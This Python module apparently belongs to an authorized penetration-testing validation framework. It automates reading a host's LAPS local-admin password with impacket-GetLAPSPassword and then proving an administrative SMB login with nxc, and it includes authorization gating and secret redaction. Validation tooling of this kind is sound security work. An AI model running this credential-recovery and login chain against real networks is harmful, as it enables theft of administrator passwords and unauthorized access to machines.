"""LAPS validation executor -- FULL (T1a).

Encodes the #66146 LAPS recipe, parameterized and non-mutating:

    impacket-GetLAPSPassword <auth> -computer <host>   -> ms-Mcs-AdmPwd (secret)
    nxc smb <host> -u <local_admin> -p <laps_pw> --local-auth  -> authn_success

The terminal proof is a *local-admin login* with the recovered LAPS password.
The password itself is a recovered secret: it lives only in-process, is masked
in every stored argv, and never reaches the receipt; the terminal fact carries a
non-secret token over public identifiers only.

Two proof boundaries:

* ``verified_recipe = True`` -- an owned-lab disposable local administrator
  fixture proved the ordinary CLI read, local-admin login, stored-credential
  reuse, and external scorer verdict. The stock lab's LAPS password did not
  authenticate locally, so the proof is explicitly fixture-scoped. A generic
  ``[+]`` SMB line can represent Guest fallback; only ``(Pwn3d!)`` confirms
  the terminal proof.
* The read is a **gated** op: ms-Mcs-AdmPwd read was denied once by the
  classifier (#66119). A denied gate yields an incomplete receipt the harness
  reads as ``inconclusive`` -- the executor surfaces the denial, never works
  around it.

Scoring identity (the operator-supplied proof-truth facet): LAPS keys on
``{host_id}`` for operator-supplied members. ``target_identity`` resolves the finding
host through ``config.host_aliases`` so the receipt target carries that
``host_id``.
"""
from __future__ import annotations

import re
import ipaddress
from pathlib import Path
from typing import Any, Optional

from ..recommend import ParamSpec, ParamValue, values, validate_sam_name
from .. import proof
from .base import (ValidationExecutor, ExecutorContext, StepRecord, RunResult,
                   redact_argv, SecretReveal)


# GetLAPSPassword success markers: a recovered managed-password / LAPS line.
_RE_LAPS_RECOVERED = re.compile(r"(ms-?Mcs-?AdmPwd|LAPS|Managed Password|Password)", re.I)
# NXC may print [+] for a Guest fallback after invalid local credentials.
# A LAPS local-administrator proof requires the explicit administrative marker.
_RE_NXC_PWNED = re.compile(r"(?im)^\s*SMB[^\n]*\[\+\][^\n]*\(Pwn3d!\)")
# Key-value form: "LAPS password for HOST: <pw>" / "Password: <pw>" / "Password = <pw>".
_RE_LAPS_PW_KV = re.compile(r"Password(?:\s+for\s+\S+)?\s*[:=]\s*(\S+)", re.I)
# A header line naming a Password column alongside a host/account column.
_RE_LAPS_TABLE_HDR = re.compile(
    r"(computer|host|account|username|name)", re.I)


class LAPSExecutor(ValidationExecutor):
    recovers_credentials = True
    technique = "LAPS"
    technique_class = "laps"
    terminal_kind = "authn_success"
    mutating = False
    verified_recipe = True
    recipe_ref = ("LAPS = impacket-GetLAPSPassword -computer <short name> -> "
                  "local-admin login (owned-lab disposable fixture proved)")

    # ---------------------------------------------------------------- params
    def param_specs(self, ctx: ExecutorContext, finding) -> list[ParamSpec]:
        host = finding.host or ""
        try:
            ipaddress.ip_address(host)
            computer_name = None
        except ValueError:
            computer_name = host.split(".", 1)[0] or None
        return [
            ParamSpec(
                name="target_host", kind="target_host",
                description="Member host whose LAPS-managed local-admin password is "
                            "read, then used to log in.",
                recommended=host,
                rationale="The host of the aranum LAPS finding.",
            ),
            ParamSpec(
                name="computer_name", kind="computer_name",
                description="Short AD computer name for the LAPS directory lookup.",
                recommended=computer_name,
                rationale="The first DNS label of the target host; provide this when targeting an IP.",
                validator=validate_sam_name,
            ),
            ParamSpec(
                name="local_admin", kind="principal_name",
                description="Local administrator account to authenticate as with the "
                            "recovered LAPS password (--local-auth).",
                recommended="administrator",
                rationale="The default LAPS-managed local admin; override for a "
                          "renamed admin account.",
            ),
        ]

    def target_identity(self, ctx, finding, params) -> dict[str, Any]:
        host = params["target_host"].value or finding.host or ""
        return ctx.config.resolve_target_identity(host) if host else dict(finding.entity)

    def steps_preview(self, ctx, finding, params) -> list[str]:
        v = values(params)
        return [
            f"impacket-GetLAPSPassword -computer {v['computer_name']} <auth>   (gated read)",
            f"nxc smb {v['target_host']} -u {v['local_admin']} -p *** --local-auth   (= authn proof)",
        ]

    # ---------------------------------------------------------------- auth argv
    def _op_auth_target(self, cfg) -> tuple[str, list[str]]:
        target = f"{cfg.domain}/{cfg.username or ''}"
        extra: list[str] = []
        if cfg.nt_hash:
            extra = ["-hashes", cfg.nt_hash]
        elif cfg.aes_key:
            extra = ["-aesKey", cfg.aes_key]
        elif cfg.password is not None:
            target += f":{cfg.password}"
        return target, extra

    # ---------------------------------------------------------------- execute
    def execute(self, ctx: ExecutorContext, finding, params: dict[str, ParamValue]) -> dict:
        cfg = ctx.config
        v = values(params)
        host = v["target_host"]
        computer_name = v["computer_name"]
        local_admin = v["local_admin"]
        op_target, op_extra = self._op_auth_target(cfg)

        # Private recovery channel, populated before any downstream proof/cleanup.
        artifact = {"_reveal": []}
        ctx._pending_reveal_artifact = artifact

        def finish(*args):
            artifact.update(self._artifact(*args))
            return artifact

        steps: list[StepRecord] = []
        errors: list[str] = []
        gate = {"classifier": "not_required", "op": None}
        mutation = {"applied": False,
                    "rollback": {"performed": False, "method": None, "verified": False}}

        def record(name, argv, res, ok, note=""):
            steps.append(StepRecord(name=name, ok=ok, argv_display=redact_argv(argv),
                                    returncode=res.returncode, note=note))

        # 1) read ms-Mcs-AdmPwd (gated, #66119) ----------------------------
        verdict = ctx.authorizer.authorize("laps_read", {"host": host})
        if verdict == "denied":
            gate["classifier"] = "denied"
            gate["op"] = "laps_read"
            errors.append("gate_denied:laps_read")
            return finish(steps, gate, mutation, None, False, errors)
        if verdict == "approved":
            gate["classifier"] = "approved"
            gate["op"] = "laps_read"

        read_argv = ["impacket-GetLAPSPassword", op_target, "-dc-ip", cfg.dc_ip,
                     "-computer", computer_name, *op_extra]
        res = ctx.runner.run(read_argv, timeout=cfg.tool_timeout_s)
        out = res.stdout or ""
        laps_pw = self._parse_laps_pw(out)
        if laps_pw:
            artifact["_reveal"].append(SecretReveal(
                self.technique, "password", f"{host}\\{local_admin}", laps_pw,
                auth_scope="local", auth_host=host))
        read_ok = bool(laps_pw) or bool(_RE_LAPS_RECOVERED.search(out))
        record("laps_read", read_argv, res, read_ok,
               note="recovered" if read_ok else "no password")
        if not laps_pw:
            # Read succeeded but we could not parse a usable password to log in with.
            errors.append("laps_no_password" if not read_ok else "laps_pw_unparsed")
            return finish(steps, gate, mutation, None, False, errors)

        # 2) local-admin login = the terminal proof -----------------------
        login_argv = ["nxc", "smb", host, "-u", local_admin, "-p", laps_pw, "--local-auth"]
        res = ctx.runner.run(login_argv, timeout=cfg.tool_timeout_s)
        lout = res.stdout or ""
        login_ok = bool(_RE_NXC_PWNED.search(lout))
        record("local_login", login_argv, res, login_ok,
               note="pwn3d" if login_ok else
               "local-admin login not confirmed with recovered LAPS password")
        if not login_ok:
            errors.append("local_login_failed")

        terminal_fact = proof.build_terminal_fact(
            self.terminal_kind, ok=login_ok, impersonated=local_admin,
            predicate=f"local-admin login on {host} with recovered LAPS password",
            proof_token=proof.proof_token("LAPS", host, local_admin,
                                          "pwn3d" if _RE_NXC_PWNED.search(lout) else "auth"),
            extra={"host": host},
        )
        complete = login_ok
        return finish(steps, gate, mutation, terminal_fact, complete, errors)

    def revealed_secrets(self, artifact: dict) -> list[SecretReveal]:
        return list(artifact.get("_reveal", []))

    # ---------------------------------------------------------------- helpers
    @staticmethod
    def _parse_laps_pw(stdout: str) -> Optional[str]:
        """Recover the LAPS password from GetLAPSPassword output.

        The installed Impacket 0.13.1 emits a table with two-space column
        boundaries and multiword headers. Key-value output and a simple
        whitespace table remain accepted for other supported versions.
        Unrecognized output leaves the chain incomplete.
        """
        # 1) key-value forms.
        m = _RE_LAPS_PW_KV.search(stdout)
        if m:
            return m.group(1)
        # 2) Impacket's table uses two or more spaces between columns. A header
        #    such as "LAPS Username  LAPS Password  LAPS Password Expiration"
        #    cannot be indexed by whitespace tokens: that selects the timestamp
        #    instead of the password.
        lines = stdout.splitlines()
        for i, line in enumerate(lines):
            low = line.lower()
            if "password" not in low or not _RE_LAPS_TABLE_HDR.search(line):
                continue
            columns = re.split(r"\s{2,}", line.strip())
            separator = r"\s{2,}" if len(columns) > 1 else r"\s+"
            pw_col = next((j for j, t in enumerate(columns)
                           if "password" in t.lower() and "expiration" not in t.lower()), None)
            if pw_col is None:
                continue
            for data in lines[i + 1:]:
                if not data.strip() or set(data.strip()) <= set("-| "):
                    continue  # blank / separator row
                parts = re.split(separator, data.strip())
                if len(parts) > pw_col:
                    return parts[pw_col]
            break
        return None

    @staticmethod
    def _artifact(steps, gate, mutation, terminal_fact, complete, errors) -> dict:
        return {"steps": [s.as_step() for s in steps], "gate": gate,
                "mutation": mutation, "terminal_fact": terminal_fact,
                "complete": complete, "errors": errors}
